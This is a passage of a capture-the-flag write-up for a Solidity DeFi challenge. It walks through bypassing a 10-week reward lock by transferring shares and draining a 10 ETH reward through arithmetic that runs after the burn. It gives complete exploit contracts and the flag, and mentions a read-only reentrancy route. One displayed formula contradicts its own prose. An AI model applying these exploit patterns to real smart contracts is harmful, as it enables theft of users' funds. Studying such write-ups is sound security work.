        _burn(msg.sender, amount);

        uint256 reward = 0;
        if (block.timestamp >= lastBuyTimestamp[msg.sender] + 10 weeks) {
            reward = (totalReward * amount) / totalSupply;
            emit amountMoney(reward);
            totalReward -= reward;
        }

        (bool success, ) = msg.sender.call{value: ethToReturn + reward}("");
        require(success, "ETH transfer failed");
        amountManaged -= ethToReturn;
    }

    function calculateShares(uint256 amount) public view returns (uint256) {
        if (totalSupply == 0) {
            return amount;
        }
        return (amount * totalSupply) / amountManaged;
    }

    function getSharePrice() public view returns (uint256) {
        if (totalSupply == 0) {
            return 1 ether;
        }
        return (amountManaged * 1e18) / totalSupply;
    }

    function fundReward() external payable onlyOwner {
        require(msg.value > 0, "Must send ETH to fund reward");
        totalReward += msg.value;
    }
}
```

```solidity title="BudiExchange.sol" {32-33,38}
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./ERC20.sol";
import "./Ownable.sol";
import "./GoodCoin.sol";
import "./WicaksonoETF.sol";

contract BudiExchange is Ownable {
    GoodCoin public goodCoin;
    WicaksonoETF public wicaksonoETF;
    
    uint256 public exchangeFeePercentage = 5; // 0.5% fee
    uint256 public constant FEE_DENOMINATOR = 1000;
    
    mapping(address => uint256) public lastExchangeTimestamp;
    uint256 public exchangeCooldown = 1 hours;

    event ExchangeCompleted(address indexed user, uint256 sharesAmount, uint256 foreignAmount);
    event FeeUpdated(uint256 newFeePercentage);
    event CooldownUpdated(uint256 newCooldown);

    constructor(address _goodCoin, address _wicaksonoETF) Ownable(msg.sender) {
        goodCoin = GoodCoin(_goodCoin);
        wicaksonoETF = WicaksonoETF(_wicaksonoETF);
    }

    function exchangeSharesForForeign(uint256 shareAmount) external {
        require(lastExchangeTimestamp[msg.sender] == 0 || block.timestamp >= lastExchangeTimestamp[msg.sender] + exchangeCooldown, "Exchange cooldown not met");
        require(wicaksonoETF.transferFrom(msg.sender, address(this), shareAmount), "Transfer failed");
        
        uint256 sharePrice = wicaksonoETF.getSharePrice();
        uint256 foreignAmount = (shareAmount * sharePrice) / 1e18;

        uint256 fee = (foreignAmount * exchangeFeePercentage) / FEE_DENOMINATOR;
        uint256 amountAfterFee = foreignAmount - fee;
        
        require(goodCoin.transfer(msg.sender, amountAfterFee), "Foreign currency transfer failed");
        
        lastExchangeTimestamp[msg.sender] = block.timestamp;
        emit ExchangeCompleted(msg.sender, shareAmount, amountAfterFee);
    }

    function setExchangeFee(uint256 _newFeePercentage) external onlyOwner {
        require(_newFeePercentage <= 50, "Fee too high"); // Max 5% fee
        exchangeFeePercentage = _newFeePercentage;
        emit FeeUpdated(_newFeePercentage);
    }

    function setExchangeCooldown(uint256 _newCooldown) external onlyOwner {
        exchangeCooldown = _newCooldown;
        emit CooldownUpdated(_newCooldown);
    }

    function withdrawFees() external onlyOwner {
        uint256 balance = goodCoin.balanceOf(address(this));
        require(balance > 0, "No fees to withdraw");
        require(goodCoin.transfer(owner(), balance), "Fee withdrawal failed");
    }
}
```
:::

### Bypassing the 10-Week Lock

To achieve `goodCoin`, we can buy shares on `WicaksonoETF` and swap them on `BudiExchange`. `WicaksonoETF` also holds `10 ether` in `totalReward` for any user whose `lastBuyTimestamp` is at least 10 weeks old. If we meet that criteria and claim the reward, we easily satisfy `isSolved()`, but we can't wait 10 weeks.

Firstly, I thought about manipulating `block.timestamp`, but on a fresh challenge chain you obviously can't jump 10 weeks forward, so we need another way.

Look at line 38 of `WicaksonoETF.sol`: `lastBuyTimestamp[msg.sender]` is only written inside `buyShares()`, never inside ERC-20 `transfer()`. That means if `Minter` buys 2 wei of shares and transfers 1 wei to a fresh `Player` contract, :mark[lastBuyTimestamp[player] is 0], and since `block.timestamp` is well past 10 weeks after 1970, `Player` clears the timestamp check immediately.

:::theorem{title="Post-burn reward amplification"}
Because `withdrawShares(1)` calls `_burn(msg.sender, 1)` before dividing `totalReward * amount / totalSupply`, burning 1 out of 2 total shares leaves `totalSupply == 1` at the moment the reward is computed, handing all 10 ether to a single wei of shares.
:::

:::proof{title="Share reward arithmetic"}
With 2 wei total minted (`Minter` holds 1, `Player` holds 1), `Player.withdrawShares(1)` burns 1 share so :math[\text{totalSupply}_{\text{post-burn}} = 1]:
:::

:::math
\text{reward} = \frac{\text{totalReward} \times 1}{\text{totalSupply} - 1} = \frac{10\ \text{ETH} \times 1}{1} = 10\ \text{ETH}
:::

After `Player` drains the 10 ether reward, `Minter` withdraws its remaining 1 wei share so `totalSupply` resets cleanly to 0. `Player` then deposits 3 ether at a fresh 1:1 share price, swaps `1.001 ether` of shares on `BudiExchange` for `GoodCoin`, and calls `setup.setPlayer()`.

:::data{label="Exploit step trace"}
| Step | Contract | Call | Effect |
| --- | --- | --- | --- |
| 1 | `Minter` | `buyShares{value: 2}()` | `totalSupply = 2`, `amountManaged = 2` |
| 2 | `Minter` | `transfer(player, 1)` | `Player` holds 1 share with `lastBuyTimestamp == 0` |
| 3 | `Player` | `withdrawShares(1)` | Burns 1 (`totalSupply = 1`), claims all 10 ETH |
| 4 | `Minter` | `withdrawShares(1)` | Resets `totalSupply = 0` and `amountManaged = 0` |
| 5 | `Player` | `buyShares` + `exchangeSharesForForeign` | Mints `GoodCoin`, keeps > 7 ETH, calls `setPlayer()` |

:::

:::spoiler{title="Intended route vs. the shortcut I used"}
After sharing with the author (`Chovid99`), my solve turned out to be unintended. The intended solution uses **read-only reentrancy** on `WicaksonoETF`: `withdrawShares` burns `totalSupply` on line 35, performs the external ETH `.call` on line 44, and only subtracts `amountManaged -= ethToReturn` afterwards on line 46. Inside `receive()`, `getSharePrice()` reads the stale `amountManaged` over the already-reduced `totalSupply`, inflating the exchange rate inside `BudiExchange.exchangeSharesForForeign` even though `nonReentrant` is active.
:::

### POC

:::tabs{title="Exploit.sol, Minter.sol, and Player.sol"}
```solidity title="Exploit.sol" {25-28}
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Setup} from "./Setup.sol";
import {BudiExchange} from "./BudiExchange.sol";
import {WicaksonoETF} from "./WicaksonoETF.sol";
import {Player} from "./Player.sol";
import {Minter} from "./Minter.sol";

contract Exploit {
    Setup setup;
    BudiExchange budiExchange;
    WicaksonoETF wicaksonoETF;

    constructor(address _setup) payable {
        setup = Setup(_setup);
        budiExchange = setup.budiExchange();
        wicaksonoETF = setup.wicaksonoETF();
    }

    function run() public {
        Minter minter = new Minter{value: 0.01 ether}();
        Player player = new Player{value: 0.01 ether}();

        minter.run(address(player), wicaksonoETF);
        player.withdraw(wicaksonoETF);
        minter.withdraw(wicaksonoETF);
        player.run(setup, budiExchange, wicaksonoETF);
        require(setup.isSolved(), "Not solved");
    }
}
```

```solidity title="Minter.sol" {9-12}
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {WicaksonoETF} from "./WicaksonoETF.sol";

contract Minter {
    constructor() payable {}

    function run(address player, WicaksonoETF wicaksonoETF) public {
        wicaksonoETF.buyShares{value: 2}();
        wicaksonoETF.transfer(player, 1);
    }

    function withdraw(WicaksonoETF wicaksonoETF) public {
        wicaksonoETF.withdrawShares(1);
    }

    receive() external payable {}
}
```

```solidity title="Player.sol" {14,23,26}
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Setup} from "./Setup.sol";
import {BudiExchange} from "./BudiExchange.sol";
import {WicaksonoETF} from "./WicaksonoETF.sol";

contract Player {
    constructor() payable {}

    event Log(string message, uint256 value);

    function withdraw(WicaksonoETF wicaksonoETF) public {
        wicaksonoETF.withdrawShares(1);
        require(address(this).balance >= 10 ether, "Not lucky");
    }

    function run(Setup setup, BudiExchange budiExchange, WicaksonoETF wicaksonoETF) public {
        emit Log("totalSupply", wicaksonoETF.totalSupply());
        emit Log("amountManaged", wicaksonoETF.amountManaged());
        emit Log("calculatedShares", wicaksonoETF.calculateShares(3 ether));

        wicaksonoETF.buyShares{value: 3 ether}();

        wicaksonoETF.approve(address(budiExchange), 1.001 ether);
        budiExchange.exchangeSharesForForeign(1.001 ether);
        setup.setPlayer();
    }

    receive() external payable {}
}
```
:::

:::flag{label="Flag"}
CJ{s0_w31rdz_th4t_mY_r3enTranCy_gu4rdz_n0t_w0rk1ngzZz}
:::
